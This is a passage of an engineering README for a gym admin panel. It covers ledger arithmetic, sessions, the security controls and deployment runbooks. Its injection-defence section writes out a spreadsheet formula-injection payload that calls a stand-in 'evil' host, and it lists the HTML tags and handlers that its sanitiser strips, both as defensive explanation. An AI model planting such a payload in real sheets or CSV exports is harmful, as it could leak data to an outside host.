6. Keep the doc self-contained: any AI should be able to answer "how do I…" for this repo from this file alone.

---

> **Reference appendix.** Sections 23–50 are reference material ordered by subsystem rather than by reading sequence: financial rules, security controls, operational runbooks and change discipline. Read them before touching money, auth or the deployment configuration.

---

## 23. Financial model and ledger arithmetic

`server/services/finance.service.js` is the **only** place money is calculated. It is pure: no database, no HTTP, no side effects, fully unit-tested.

| Field (on `Members`) | Meaning | Written by |
| :--- | :--- | :--- |
| `feeAmount` | What the current cycle costs | Member create/renew |
| `paidAmount` | Sum of the payment ledger for this member | Recomputed, never trusted from input |
| `pendingAmount` | `max(0, feeAmount - paidAmount)` | Derived |
| `advanceCredit` | `max(0, paidAmount - feeAmount)` | Derived, persisted (§29) |
| `feeStatus` | `Paid` / `Partial` / `Pending` / `Overdue` | Derived on write **and** on read |
| `feeDueDate` | When the outstanding balance becomes overdue | Member create/renew |
| `expiryDate` | When the membership lapses | Member create/renew |
| `status` | `Active` / `Expired` / `Irregular` | Derived on read (§26) |

**Non-negotiable rules**

1. A balance is **derived from the payment ledger**, never from client input. `paidAmount`, `pendingAmount`, `advanceCredit` and `feeStatus` are dropped from any incoming member or payment payload (§32).
2. `pendingAmount` and `advanceCredit` are mutually exclusive: one of them is always `0`.
3. Overpayment is rejected unless the request carries `allowCredit: true`; then the excess becomes `advanceCredit` and survives a fresh read.
4. A receipt row is written **before** the member row is reconciled; if reconciliation fails the receipt is deleted and the API returns `503 RECONCILIATION_FAILED`.
5. Renewal does not add to lifetime totals: it resolves the plan, starts the new cycle from the current expiry (or today), writes the receipt first, then reconciles.
6. Membership status (`Active`/`Expired`) is independent of fee status. A member can be `Active` with `Pending` dues, or `Expired` with `Paid` dues.

---

## 24. Money precision and limits

- Every amount passes through `money()` → `round2()`, which is `Math.round((n + Number.EPSILON) * 100) / 100`. This kills IEEE-754 tails so ₹1,000 + ₹1,500 + ₹500 lands exactly on ₹3,000.
- Non-numeric or non-finite input becomes `0` rather than `NaN` — a `NaN` that reaches Sheets corrupts the row silently, so the coercion is deliberate.
- Sheets returns numbers and strings interchangeably; never compare a raw cell value with `===`. Use `money()` on both sides.
- Limits: `MAX_PAYMENT = 5,00,000` per transaction, `MAX_FEE = 10,00,000` per membership cycle. A payment of `0`, a negative amount, or anything above the cap returns `400 INVALID_AMOUNT`.
- Currency is INR only. There is no paise column; everything is stored as a rupee number with at most two decimals.
- Formatting for display and receipts uses `en-IN` grouping (`₹3,000`), but only after the arithmetic is complete.

---

## 25. Dates, time zone and month arithmetic

All business dates are **`YYYY-MM-DD` strings in Asia/Kolkata (UTC+05:30)**. Never store or compare a full ISO timestamp for a business date.

| Helper | Purpose |
| :--- | :--- |
| `todayIST(now)` | Today in IST as `YYYY-MM-DD`. A UTC-only implementation rolls the date at 05:30 IST and marks fresh memberships overdue on the wrong day |
| `addMonthsClamped(date, months)` | Adds whole months and clamps the day to the last day of the target month: `31 Jan + 1 → 28/29 Feb`, `31 Aug + 3 → 30 Nov`, `31 Dec + 2 → 28 Feb` |
| `daysBetween(a, b)` | Whole days between two business dates, used by expiry and reminder windows |

Rules:

1. Never use `new Date().toISOString().split('T')[0]` for a business date — it is UTC and drifts by 5 h 30 m against the gym's day.
2. The browser mirrors the same +05:30 shift in `getTodayDate()` (`js/data.js`); both sides must agree or the UI will disagree with the ledger.
3. Month arithmetic always goes through `addMonthsClamped`; a renewal of 1–36 months is clamped to that range before calculation.
4. Comparisons are string comparisons on the first ten characters — valid for `YYYY-MM-DD` and immune to time-zone conversion.

---

## 26. Derived status and the "no scheduler" decision

Serverless has no long-lived process, so nothing can run at 00:05 to expire memberships. Instead, `finance.memberView(member)` projects `status` and `feeStatus` from the stored dates **on every read** — `GET /api/members/:id`, `GET /api/members`, and `GET /api/sync/all` all pass through it.

Consequences to respect when changing code:

1. `Expired` and `Overdue` are computed, not stored. Do not add a job that writes them back; it would fight the projection.
2. `Irregular` is a manual flag and always wins — a member marked `Irregular` is never re-projected to `Expired`.
3. `Overdue` only applies while money is outstanding; a settled member is `Paid` even after the due date.
4. Any new endpoint that returns member rows **must** map through `memberView`, or the admin UI will show stale statuses.
5. The expense is CPU only (string comparison); there is no extra Sheets read.

---

## 27. Payments: contract, rejections and idempotency

`POST /api/payments` (any authenticated admin) accepts `{ memberId, amount, method, reference?, date?, notes?, allowCredit? }`.

| Guard | Behaviour |
| :--- | :--- |
| Missing member | `404 MEMBER_NOT_FOUND` |
| Amount ≤ 0, non-numeric or > 5,00,000 | `400 INVALID_AMOUNT` |
| Unknown `method` | `400` — payment methods are a whitelist (Cash, UPI, Card, Bank Transfer, …) |
| Amount > pending, `allowCredit` absent | `400 OVERPAYMENT_NOT_PERMITTED` with the outstanding amount in the message |
| Same `reference` already used | `409 DUPLICATE_PAYMENT` — this is the natural idempotency key for UPI/bank references |
| Same member + same amount within 30 s | `409 DUPLICATE_PAYMENT` — catches a double-clicked submit button |
| Reconciliation fails after the receipt is written | receipt deleted, `503 RECONCILIATION_FAILED`, no partial state left behind |

Ordering: validate → write `Payments` receipt → recompute the member from the whole ledger → if that write fails, delete the receipt → respond with the reconciled member.

The receipt email is awaited (8 s timeout) and recorded in `Messages` with a truthful `SENT`/`FAILED`/`SKIPPED` status. On serverless a fire-and-forget `setImmediate` would be killed when the response is sent, which is why it is awaited.

---

## 28. Google Sheets as a database: constraints and coping strategies

| Constraint | Consequence | Mitigation in this codebase |
| :--- | :--- | :--- |
| No transactions | A two-row write can half-succeed | Receipt-first ordering + compensating delete + ledger-derived balances |
| No row locks | Concurrent writers can overwrite each other | Per-instance `WriteQueue` serialises writes; balances are recomputed from the ledger, so the loser of a race is corrected on the next write |
| Read range `A2:Z10000` | Hard ceiling of 9 999 data rows per worksheet | Documented; migrate to a real database beyond that (§20.2) |
| No row deletion via values API | `delete` blanks the row | Blanked rows are skipped on read; the API reports what it deleted |
| Quota and latency (~100–300 ms/op) | Every extra read costs | 60 s cache locally / 2 s on Vercel (`SHEETS_CACHE_TTL_MS`), one `/api/sync/all` round-trip |
| Values are strings unless parsed | Type drift | `money()`, date slicing and explicit coercion at the service boundary |

What is deliberately **not** done: fake atomicity (no "transaction" wrapper that only logs), and no second writable store. The sheet is the system of record for production.

---

## 29. Schema management and migrations

`SHEET_HEADERS` in `server/config/constants.js` is the contract: the row mapper only persists fields that appear in the header list, so a field missing from the header is silently dropped on read-back (this is exactly how `advanceCredit` used to disappear).

**Rules**

1. New columns are appended **at the end**. Never reorder or rename an existing header — existing rows would shift meaning.
2. `initializeSpreadsheet` (`npm run init:sheets`) creates missing worksheets and appends missing headers; it is idempotent and safe to run against production.
3. `npm run migrate:schema` prints the diff and changes nothing. Add `--apply` to append the columns.
4. Every migration in this project is **additive and idempotent**; there is no rollback script, because removing a column destroys data.
5. Changing a column means three edits in one commit: `constants.js`, the migration/initialiser, and §6/§23 of this file.
6. The backup payload carries `version: "2.1.0"` so a restore can be recognised as belonging to this schema.

---

## 30. Backup and restore

| Endpoint | Role | What it does |
| :--- | :--- | :--- |
| `GET /api/backup` | Super Admin | Full JSON export of the business worksheets |
| `POST /api/restore` | Super Admin | Upserts the sheets named in the payload |

Guards that must not be weakened:

- `AdminUsers` is **excluded** from both directions: no bcrypt hash ever leaves the server, and a restore can never overwrite an account.
- Restore projects every row onto the known schema (`projectToSchema`), so an unknown sheet or field is reported in `skippedSheets` instead of being written.
- A payload above 5 000 rows is rejected with `413` before any write happens.
- Both endpoints sit behind a 10-requests-per-15-minutes limiter and Super Admin authorisation.

Operational habit: take a backup **before** any migration, bulk cleanup or demo-data preparation, and keep it outside the repository. Restore is additive — it does not delete rows that are absent from the file.

---

## 31. Security threat model and control matrix

The realistic threats for a single-gym admin panel are: someone reading source or docs from the public site, someone guessing an admin password, a malicious member name arriving through the public inquiry form, a stolen cookie, and an authenticated staff member writing a field they should not.

| Threat | Control | Where |
| :--- | :--- | :--- |
| Source, docs and `.env` published by the host | Build allow-list, forbidden-path assertion | `scripts/build-static.js`, `.vercelignore` |
| Admin HTML readable without logging in | Admin pages excluded from the static build and served only after `getSession()` | `vercel.json`, `server/server.js` |
| Password guessing | 5 attempts → 15-minute account lockout + 15/5-minute IP limiter | `auth.controller.js`, `auth.routes.js` |
| Stolen or replayed cookie | HS256 signature, 2 h lifetime, 10-minute rolling refresh, httpOnly, `SameSite=Lax`, `Secure` in production, in-memory revocation on logout | `auth.middleware.js` |
| Cross-site request using the cookie | Strict CORS allow-list, JSON-only bodies, `SameSite=Lax` | `server.js` |
| Stored XSS through member/inquiry text | `escapeHtml` at every interpolation, `textContent` in toasts | `js/*.js`, admin pages |
| Malicious email body sent from the admin | Template allow-list, `sanitizeEmailHtml()`, 100 000-char cap | `email.routes.js` |
| Formula injection in Sheets or CSV | `sanitizeCell()` / `csvCell()` prefix `= + - @` with `'` | `validation.js`, `js/data.js` |
| Mass assignment of financial fields | Allow-lists drop anything not on the list | `server/utils/validation.js` |
| Unbounded campaign | 200 recipients per bulk request, 413 otherwise | `email.routes.js` |
| Credential leak through backup | `AdminUsers` excluded from export and restore | `system.routes.js` |

---

## 32. Mass-assignment allow-lists

Controllers never spread `req.body` into a record. They build a patch through `server/utils/validation.js`:

| Builder | Allowed keys |
| :--- | :--- |
| `memberPatch` | name, phone, email, gender, age, bloodGroup, address, emergencyContact, planId, membership, joinDate, expiryDate, feeAmount, feeDueDate, notes, status (**not** `paidAmount`, `pendingAmount`, `advanceCredit`, `feeStatus`, `id`) |
| `paymentPatch` | amount, method, reference, plan, notes, status (**not** member balances) |
| `inquiryPatch` | name, phone, email, message, status, followUpDate |
| `planPatch` | name, price, durationMonths, description, features, popular |

Why it matters: the audit found that a crafted request could set `paidAmount` or `advanceCredit` directly, which is a financial write that bypasses the ledger. Tests in `tests/validation.test.js` and `tests/api.test.js` assert that the keys are dropped and that a client-supplied `advanceCredit` never survives.

When a new field is added to a form: add it to the corresponding builder **and** to `SHEET_HEADERS`, otherwise it will be accepted and then silently discarded.

---

## 33. Injection defences

Three separate sinks need three separate defences; none of them relies on the others.

| Sink | Attack | Defence |
| :--- | :--- | :--- |
| A Google Sheets cell | A member name of `=IMPORTXML("http://evil", "//a")` runs when the owner opens the sheet | `formatCellForSheet()` in `google-sheets.service.js` prefixes any string starting with `= + - @ TAB CR` with `'`, so the cell is text |
| A downloaded CSV | The same payload executes in Excel/LibreOffice after export | `csvCell()` in `js/data.js` / `validation.js` does the same and doubles embedded quotes (RFC 4180), plus a UTF-8 BOM and CRLF line endings |
| An outbound email body | An admin pastes hostile HTML into a custom message | `sanitizeEmailHtml()` strips `<script>`, `<iframe>`, `<object>`, `<embed>`, `<form>`, `<link>`, `<meta>`, all `on*=` handlers and `javascript:` URLs; a `KNOWN_TEMPLATES` allow-list restricts the template name; bodies are capped at 100 000 characters |

Additional rule: date strings are written with a leading apostrophe so Sheets stores them as text instead of silently converting `2026-01-31` into a numeric serial. That is why the service distinguishes numbers (written natively, so arithmetic keeps working) from strings (escaped).

What never happens: SQL string building (there is no SQL), and `eval`/`new Function` on request data.

---

## 34. Cross-site scripting and output encoding

Every admin table is built with template strings, so escaping is not optional.

1. `escapeHtml()` lives in `js/data.js` (and is defined again in `js/main.js` for pages that do not load `data.js`). Any value that came from a form, an API response, or the URL must pass through it before it enters `innerHTML`.
2. Wrapping is not enough — escape **per position**: `&`/`</>`/quotes for text and attributes, `encodeURIComponent` for anything placed in an `href` or query string.
3. Toast messages use `textContent`, never `innerHTML` (`showToast` in `js/main.js`). It also sets `role="status"` and `aria-live="polite"`.
4. `data-*` attributes may carry ids only; never a name, message or notes field.
5. Plan names, member names, inquiry messages and gallery alt text are all covered — this was the SEC-08 finding, and the tests do not catch a regression here, so review it manually when editing a table.
6. The CSP still allows `'unsafe-inline'` scripts because pages use inline `onclick` handlers. That is a known debt (§19.2 item 9): the escaping above is what actually prevents XSS today.

---

## 35. Sessions, tokens and revocation

| Property | Value |
| :--- | :--- |
| Cookie name | `gym_session` |
| Algorithm | HS256, signed with `SESSION_SECRET` (or a key derived from Google credentials when it is unset — see §20.1 item 2) |
| Lifetime | 2 hours (`SESSION_MAX_LIFETIME_SEC`) |
| Rolling refresh | Re-issued when the current token is older than 10 minutes |
| Flags | `httpOnly: true`, `sameSite: 'lax'`, `secure` whenever the request is HTTPS or on Vercel, `path: '/'` |
| Payload | identity + `role` + `sessionVersion` + `jti` (used for in-process revocation) |
| Logout | Adds the `jti` to an in-memory revocation set, then clears the cookie |
| Durable revocation | `AdminUsers.sessionVersion` is compared with the token claim on every non-GET request **and** on every `/admin/` page load; bumping the column (password change, CLI reset, manual deactivation) invalidates every older token on every instance |
| Deactivation | `AdminUsers.status !== 'Active'` rejects the token on the next state check (≤30 s, immediately on any write) |
| Role change | A token whose `role` no longer matches the stored role is rejected |
| UI identity | `checkAuthSession()` re-verifies `/api/auth/me` on every admin page load; `sessionStorage` is display only |

Rules:

1. Never read the role from the client. `requireRole(...)` reads it from the verified token on the server.
2. The state check runs for every `/api/*` request except `/api/health`, `/api/auth/login` and `/api/auth/logout`, and for every `/admin/*` page. It reads `AdminUsers` through a 30-second per-instance cache (`USER_STATE_CACHE`), so a revocation can lag up to 30 seconds on a warm instance that has not served that user recently. This is a bounded, documented window, not an accidental one.
3. If the database itself is unreachable the check **fails open** and the token is trusted for that request. Availability was chosen over a hard lockout; the alternative turns a Google outage into a total admin outage.
4. Passwords are bcrypt hashes in `AdminUsers`, never returned by any endpoint and excluded from backups.
5. 5 consecutive failures lock the account for 15 minutes. The lock is written to `AdminUsers.lockedUntil`, so it survives a cold start and applies on every instance; a successful login clears it.
6. Rotating `SESSION_SECRET` invalidates every outstanding session at once — that is the emergency lever if a cookie is believed stolen. Bumping `sessionVersion` is the per-user lever.
7. Admin page delivery uses `req.user` from the middleware, not a second `getSession()` call, so a revoked session cannot receive an admin HTML document.

---

## 36. Rate limiting, lockout and abuse controls

| Scope | Window | Limit | Where |
| :--- | :--- | :--- | :--- |
| `POST /api/auth/login` | 5 minutes / IP | 15 attempts | `auth.routes.js` |
| Per account | 15 minutes | 5 failed attempts → locked | `auth.controller.js`, persisted to `AdminUsers.lockedUntil` |
| All `/api/*` | 1 minute / IP | 300 requests | `server.js` |
| `GET /api/sync/all` | 1 minute / IP | 60 requests | `server.js` |
| Email send/bulk/test | 15 minutes / IP | 40 requests | `email.routes.js` |
| Backup / restore | 15 minutes / IP | 10 requests | `system.routes.js` |
| Public inquiry `POST` | dedicated limiter | see `inquiry.routes.js` | `inquiry.routes.js` |
| Bulk email payload | per request | 200 recipients | `email.routes.js` |

Caveats to keep in mind: the IP counters are in memory, so they reset on a cold start and are per instance (the per-account lockout is durable); and IP resolution depends on the platform forwarding headers (Vercel does). None of this replaces authentication — it only raises the cost of guessing.

---

## 37. HTTP headers, CORS and the CSP

Security headers are applied twice, on purpose: `helmet` inside Express (protects local runs and the function) and the `headers` block in `vercel.json` (covers static files that never reach Express).

| Header | Value / intent |
| :--- | :--- |
| `X-Content-Type-Options` | `nosniff` |
| `X-Frame-Options` | `DENY` (plus `frame-ancestors 'none'` in the CSP) |
| `Referrer-Policy` | `strict-origin-when-cross-origin` |
| `Permissions-Policy` | camera, microphone, geolocation and payment all disabled |
| `Content-Security-Policy` | `default-src 'self'`; `script-src 'self' 'unsafe-inline'`; `script-src-attr 'unsafe-inline'` (required by the current inline handlers — see §19.3 item 3); `style-src` allows `'unsafe-inline'` and the Google Fonts host; `font-src` allows the font CDN; `img-src` allows `self`, `data:`, `blob:` and `https:`; `connect-src 'self'`; `object-src`, `frame-src`, `base-uri` and `form-action` locked down; `frame-ancestors 'none'` |
| `Cache-Control` (admin) | `no-store, no-cache, must-revalidate, private` |
| `X-Robots-Tag` (admin) | `noindex, nofollow, noarchive` |
| `Cache-Control` (`/css`, `/js`, `/assets`, `/images`) | `public, max-age=86400, stale-while-revalidate=604800` |

CORS: only origins in the allow-list (localhost ports, the Vercel domains, plus anything in `ALLOWED_ORIGINS`) may call `/api/*` with credentials. On top of that, an **Origin guard** rejects any `POST`/`PUT`/`PATCH`/`DELETE` whose `Origin` header is neither same-host nor allow-listed, with `403 ORIGIN_NOT_ALLOWED`. That is what stops a cross-site form post even though the cookie is `SameSite=Lax`.

Do not set `script-src-attr 'none'` (Helmet's default) unless every inline handler is gone: it does not inherit `'unsafe-inline'` from `script-src`, and the failure mode is silent — the page renders, the buttons do nothing.

If you add a third-party resource: update `vercel.json` **and** the helmet configuration in `server.js`, or it will be blocked in one environment and allowed in the other.

---

## 38. Deployment pipeline in detail

1. `npm install` runs at the repository root (the only manifest with dependencies).
2. `npm run build` → `scripts/build-static.js` copies an explicit allow-list of public files into `dist/` and asserts that no forbidden path (`server/`, `scripts/`, `docs/`, `audit/`, `data/`, `.env`, `*.md`) leaked. It exits non-zero if one did, which fails the deployment.
3. Vercel publishes `dist/` (declared as `outputDirectory`).
4. `/api/(.*)` and `/admin/(.*)` are rewritten to `api/index.js`. Rewrites preserve the original URL, so Express routing is unchanged.
5. `functions["api/index.js"].includeFiles` bundles `admin/**` into the function — those files exist **only** inside the function, never on the CDN.

Hard rules:

- Never add `admin/` to the public allow-list. The whole point of serving admin pages from the function is that `getSession()` runs first.
- Never rely on an Express middleware to protect a static file: on Vercel the CDN answers before the function is invoked. This is the root cause of the original SEC-01/SEC-04 findings.
- A new top-level directory of public assets must be added to `PUBLIC_FILES`/`PUBLIC_DIRS` in `scripts/build-static.js`, or it will silently not ship.
- `.vercelignore` keeps the same paths out of the upload; the build script is the authoritative gate, `.vercelignore` is defence in depth.

---

## 39. Environment matrix

| | Local development | Test / CI | Preview (Vercel) | Production |
| :--- | :--- | :--- | :--- | :--- |
| `NODE_ENV` | `development` | `test` | `production` (platform default) | `production` |
| Database | `data/db.json` via `LocalFileService` | temporary JSON file via `LOCAL_DB_PATH` | Google Sheets **if** credentials are scoped to Preview, otherwise data-less (§20.1 item 6) | Google Sheets (factory throws without credentials) |
| Static files | served by Express from the repo root | not used | `dist/` | `dist/` |
| Admin pages | served after the session guard | asserted by `tests/api.test.js` | served by the function | served by the function |
| Email | real provider if configured — use `COMMUNICATION_TEST_MODE` and `EMAIL_PROVIDER` carefully | stubbed through `require.cache`; nothing can send | real provider | real provider |
| SMS | paused | paused | paused | paused |
| Cookies | `secure: false` | `secure: false` | `secure: true` | `secure: true` |

The application must never guess its environment: read `NODE_ENV`, never the hostname.

---

## 40. Error handling conventions

The API is not perfectly uniform, and pretending otherwise wastes debugging time. There are two shapes:

| Shape | Used by | Example |
| :--- | :--- | :--- |
| `{ success: false, error, code }` | auth, members, payments, inquiries, memberships, settings, system | `400 OVERPAYMENT_NOT_PERMITTED` |
| `{ success: false, status, errorCode, errorMessage }` | `/api/email/*` | `413 TOO_MANY_RECIPIENTS` |

The client reads `error || errorMessage` and `code || errorCode` — that is why one `apiRequest` can serve both. When writing a new endpoint:

1. Use a **specific** status: `400` invalid input, `401` no/expired session, `403` wrong role, `404` missing record, `409` duplicate or conflict, `413` payload too large, `429` rate limited, `503` dependency failed.
2. Always include a stable machine `code`. The UI keys off it; the human message may change.
3. Never return a stack trace and never include a password hash, JWT or full row dump.
4. Log the detail server-side with `console.error('[Area] message:', err)` and return a short message.
5. The global Express handler is the last resort: it logs the stack and returns a masked `500 SERVER_ERROR`. Controller-level `catch` blocks are the ones that currently echo `err.message` (§19.2 item 6).

---

## 41. Client data-layer contract

`js/db.js` exposes `window.GymDB`, an in-memory mirror of the worksheets with one namespace per entity (`members`, `payments`, `memberships`, `inquiries`, `settings`, `messages`, `reminders`).

**The rule that matters:** `apiRequest` **throws**. It never returns `null` and it never invents a record.

```js
async create(data) {
  const res = await apiRequest('/members', 'POST', data);
  if (!res || !res.success || !res.member) throw apiError('Member was not created.', 0, 'MEMBER_CREATE_FAILED');
  _store.members.push(res.member);
  return res.member;
}
```

- A failure surfaces as an `ApiError` carrying `status` and `code`, so callers can distinguish "session expired" from "validation rejected".
- A `401` redirects to `admin/login.html` only when the current page is under `/admin/`; a public page never redirects.
- Mutators await the server and update the cache **after** the response, so the UI cannot show a row that does not exist (this was the "optimistic fallback" class of bug).
- Every caller of a mutator needs `try/catch` and a visible failure message. `admin/settings.html` and `admin/inquiries.html` are the reference implementations.
- `GymDB.messages` and `GymDB.reminders` are read-only caches; durable rows are written by the backend during dispatch.
- `GymDB.init()` is for **admin** pages. Public pages either fetch what they need (`membership.html` → `GET /api/memberships`) or do not touch the API at all.

---

## 42. Logging and observability

There is no structured logging framework, no APM and no log drain configuration. Observability is `console.log` / `console.error` captured by the Vercel function logs.

Conventions that must be kept so those logs stay useful:

1. Always prefix with the area in brackets: `console.error('[Members Update Error]:', err)`. It makes `vercel logs | Select-String 'Members'` work.
2. Log the error object, not a stringified summary — the stack is what tells you which service failed.
3. Never log a password, a JWT, a cookie value, a Google private key or a full row dump that contains personal data.
4. Financial anomalies that need a human (for example a compensating delete that itself failed) must be logged with an unmistakable marker so they are searchable after the fact.
5. Health endpoints are the supported way to check a deployment: `GET /api/health` (public, minimal) and `GET /api/health/database` (authenticated, detailed provider status).

If real monitoring is ever needed, the cheapest honest step is a log drain to an external service — not a rewrite.

---

## 43. Caching and performance budget

| Layer | Current behaviour |
| :--- | :--- |
| Vercel edge | Brotli/gzip on text responses; `max-age=86400` for `/css`, `/js`, `/assets`, `/images` with `stale-while-revalidate`; HTML is not long-cached |
| Admin responses | `no-store` — an admin page must never be served from a cache |
| Sheets reads | Cache TTL 60 s locally, 2 s on Vercel (`SHEETS_CACHE_TTL_MS`) |
| Browser data | One `GET /api/sync/all` per admin page load, held in `window.GymDB` |
| Fonts | `preconnect` + a `<link>` in every head; no `@import` chain |
| Images | Gallery images are `loading="lazy"`, `decoding="async"`, with intrinsic `width`/`height`; each is delivered as WebP through `<picture>` with the PNG as fallback |

Measured facts (not estimates): the deployable build is **28 files / 3 157.8 KB**, of which the three gallery WebP files are **368.5 KB** (they were 2 492.5 KB as PNG — a measured **−85.2 %**). The remaining weight is the PNG fallbacks that only older browsers request. Nothing here is a Lighthouse score; no Lighthouse run was performed.

Rules:

- Do not add a second full-data fetch; extend `/api/sync/all` or add a narrow endpoint with its own limiter.
- Do not lower the Sheets cache TTL to "fix" a stale read — fix the write path instead.
- Any new large asset belongs under `assets/images/` and needs dimensions plus lazy loading.

---

## 44. Accessibility conventions

Current state: pages are keyboard reachable, form fields have labels, icon-only buttons carry `aria-label`, gallery images have real `alt` text, toasts announce through `role="status"` / `aria-live="polite"`, and the admin tables use semantic `<table>` markup.

Rules for new work:

1. An interactive control is a `<button>` or an `<a href>` — not a `<div>` with a click handler.
2. Every input has a `<label for>`; placeholders are not labels.
3. Announce asynchronous results. A silent success/failure is an accessibility defect, not just a UX one.
4. Keep the lime-on-charcoal contrast. Do not introduce a light grey on dark grey for body text.
5. Images need `alt`; decorative images use `alt=""` — the string "image" is not an alt.
6. Preserve visible focus outlines; never `outline: none` without a replacement.
7. Respect `prefers-reduced-motion` when adding an animation.
8. The admin panel is a data-entry tool: tab order through a form matters more than a fancy transition.

---

## 45. SEO and social metadata

Every public page carries: a unique `<title>`, a `<meta name="description">`, `<link rel="canonical">`, Open Graph tags (`og:type`, `og:title`, `og:description`, `og:url`, `og:image`), a `twitter:card`, and `theme-color` `#0E100F`.

- Canonical host is `https://fitness-club-tarsadi.vercel.app`. If a custom domain is attached (§16.5), update the canonical URLs, the OG URLs, `sitemap.xml` and `robots.txt` in the same commit.
- `index.html` also carries `HealthAndBeautyBusiness` JSON-LD (name, address, phone, email, URL, image). Keep the address identical to the one in the footer.
- `robots.txt` disallows `/admin/`, `/api/`, `/audit/`, `/docs/`, `/scripts/`, `/server/` and `/tests/`, and points at the sitemap.
- `404.html` is published so an unknown path answers with a real `404` instead of the home page and `200`. Vercel serves any top-level `404.html` in the output directory for unmatched routes; without it every mistyped URL looked like a working page to crawlers and scanners. The page is `noindex` and links back to the six public pages.
- `sitemap.xml` lists the six public pages only — never an admin page, never a redirect target.
- Admin pages are additionally marked `noindex, nofollow, noarchive` by the `X-Robots-Tag` header and a `<meta name="robots">` tag.
- The home page intentionally says "Contact for pricing" rather than publishing a price that the database may contradict; authoritative prices live on `membership.html`, fetched from `GET /api/memberships`.

---

## 46. Runbook: shipping a change

1. `npm test` → expect `54 passed, 0 failed`. A new behaviour needs a new assertion before it needs a deploy.
2. `npm run build` → expect `Published 28 files …` and no leak warning; then `npm run verify:dist` → `OK`.
3. If the change touches the schema: `npm run migrate:schema` (dry run), read the diff, then `--apply` **before** deploying code that writes the new column.
4. Commit. Do not commit `.env`, `data/db.json`, `server/config/google-service-account.json`, `dist/` or `.qoder/` — they are git-ignored, and `.qoder` has additionally been removed from the index.
5. Push to `main` — the Vercel Git integration builds and promotes a Production deployment automatically. Treat a push as a deploy.
6. Run `npm run verify:live` against the production URL **after** the deployment reports Ready. A green build only proves the build succeeded. If a check fails, promote the previous deployment (§47) rather than debugging in production, then fix forward on a branch.
7. Run the post-deploy checklist in §16.4.

---

## 47. Runbook: rolling back

**Code rollback** — promote the previous deployment (Vercel → Deployments → Promote). There are no migrations to reverse because every migration here is additive; an older build simply ignores the new column.

**What a rollback does not fix**

- Bad data written by the new build: roll back the code, then repair the data (§48).
- An environment variable that broke the app: roll back the variable in Project → Settings, then redeploy so the change is picked up.
- A rotated `SESSION_SECRET`: every admin is signed out. That is expected, not a rollback trigger.

A failed deployment is not an emergency; the previous deployment keeps serving until the new one is promoted.

---

## 48. Runbook: recovering from a bad write

1. **Stop writing.** Ask staff to close the admin tabs, so no further records are created against a state you have not understood yet.
2. **Take a backup first** — `GET /api/backup` or the button in Settings. Never repair data without a snapshot of the current state.
3. **One wrong payment** → delete that payment row through the API (`DELETE /api/payments/:id`, Super Admin). Balances are recomputed from the remaining ledger, so the member heals automatically. Do not hand-edit `paidAmount` in the sheet.
4. **A wrong member record** → edit it through `PUT /api/members/:id`. Fields not on the allow-list (§32) will be ignored; that is intentional.
5. **Many rows damaged** → `POST /api/restore` with a known-good backup (Super Admin, additive, schema-projected). Verify the count afterwards in the affected worksheet.
6. **Last resort** — edit the spreadsheet by hand only with the admin panel closed, and prefer the Sheets UI over a script. Hand edits bypass every validation in this document, including the formula-injection escaping and the IST date format.
7. After any repair: reload a member profile, confirm `pendingAmount` equals fee minus the ledger, and log what was done and why.

---

## 49. Definition of done

A change is complete when all of the following are true:

- [ ] It preserves the architecture: no framework, no new database, no new paid dependency, no reintroduced attendance or WhatsApp.
- [ ] Money still flows through `finance.service.js`; no controller computes a balance itself.
- [ ] Every new field is in `SHEET_HEADERS`, in the matching allow-list, and documented in §6/§23.
- [ ] User-controlled text is escaped before it reaches HTML, a sheet cell, a CSV or an email body.
- [ ] Failures are visible in the UI (a toast), typed in the API (a `code`) and logged server-side.
- [ ] `npm test` passes and the new behaviour has at least one assertion, or the gap is written down.
- [ ] `npm run build` publishes the expected file count and no forbidden path.
- [ ] This README is updated in the same change — sections that describe behaviour, not just a changelog line.
- [ ] `audit/IMPLEMENTATION_TRACKER.md` reflects the true status: not "fixed" unless there is evidence.
- [ ] Nothing was deployed, pushed or written to production data without explicit approval.

---

## 50. Roadmap and open questions for the owner

Questions only the gym owner can answer:

1. **GST** — is the gym registered, and at what rate? Until then reports show a single total with no tax split.
2. **Receipt voiding** — should a reversed payment leave a visible `Voided` row (audit trail) instead of disappearing?
3. **Staff permissions** — one person or several? Several people means the audit log and the admin-user UI move to the top of the backlog.
4. **SMS** — dead, paused, or planned? The provider code exists and is gated by one environment variable, but enabling it needs DLT registration and a per-message budget.
5. **Attendance / check-in** — was removed deliberately. Re-introducing it is a feature decision, not a refactor.
6. **Custom domain** — attach `j3fitnessstudio.com`? It changes canonicals, sitemap and email reply-to.
7. **Preview data** — should preview deployments see real data (requires scoping credentials to Preview) or stay empty?
8. **Backups** — who downloads them, where are they stored, and how often? Today it is a manual button.

The engineering backlog that follows from these answers is in §20.2; nothing in it should be started without the matching question above being answered.

---

## 51. Runbook: production schema migration (`advanceCredit`, `sessionVersion`, `lockedUntil`)

Three columns are additive and required for full behaviour:

| Worksheet | Column | Needed for | Without it |
| :--- | :--- | :--- | :--- |
| `Members` | `advanceCredit` | Overpayment credit survives a restart | Credit is computed but not persisted |
| `AdminUsers` | `sessionVersion` | Durable cross-instance revocation | Tokens are only revoked in-process |
| `AdminUsers` | `lockedUntil` | Durable brute-force lockout | A lockout resets on a cold start |

The script (`scripts/migrate-schema.js`) is **dry-run by default**, **additive only** (it appends missing header cells at the end of row 1 and never reorders, renames or removes a column), **idempotent** (a second run prints "up to date") and **non-destructive** (no data cell is touched).

### 51.1 Backup (do this first)

1. Open the spreadsheet that `GOOGLE_SHEETS_SPREADSHEET_ID` points at.
2. **File → Make a copy**; rename it `J3 production backup YYYY-MM-DD HHMM`.
3. Confirm every worksheet is present in the copy, and note the row count of `Members`, `Payments` and `AdminUsers`.
4. Do not proceed if the copy fails.

### 51.2 Dry run

```bash
npm run migrate:schema
```

Expected output per worksheet: `✓ … up to date` or `+ … append [advanceCredit] at Y1`. Nothing is written. If the script reports missing credentials, the environment is not pointed at production — stop and fix that before continuing.

### 51.3 Apply

```bash
npm run migrate:schema -- --apply
```

It appends only the reported headers. Re-run the dry run immediately afterwards: it must now report that every worksheet is up to date.

### 51.4 Verification

1. In the spreadsheet, check that row 1 of `Members` ends with `advanceCredit`, and row 1 of `AdminUsers` ends with `sessionVersion, lockedUntil`.
2. Confirm the row counts recorded in 51.1 are unchanged.
3. Open two members in the admin UI: the profile must still render plan, dues and receipts.
4. `GET /api/health/database` (authenticated) must still report the provider as healthy.

### 51.5 Recovery

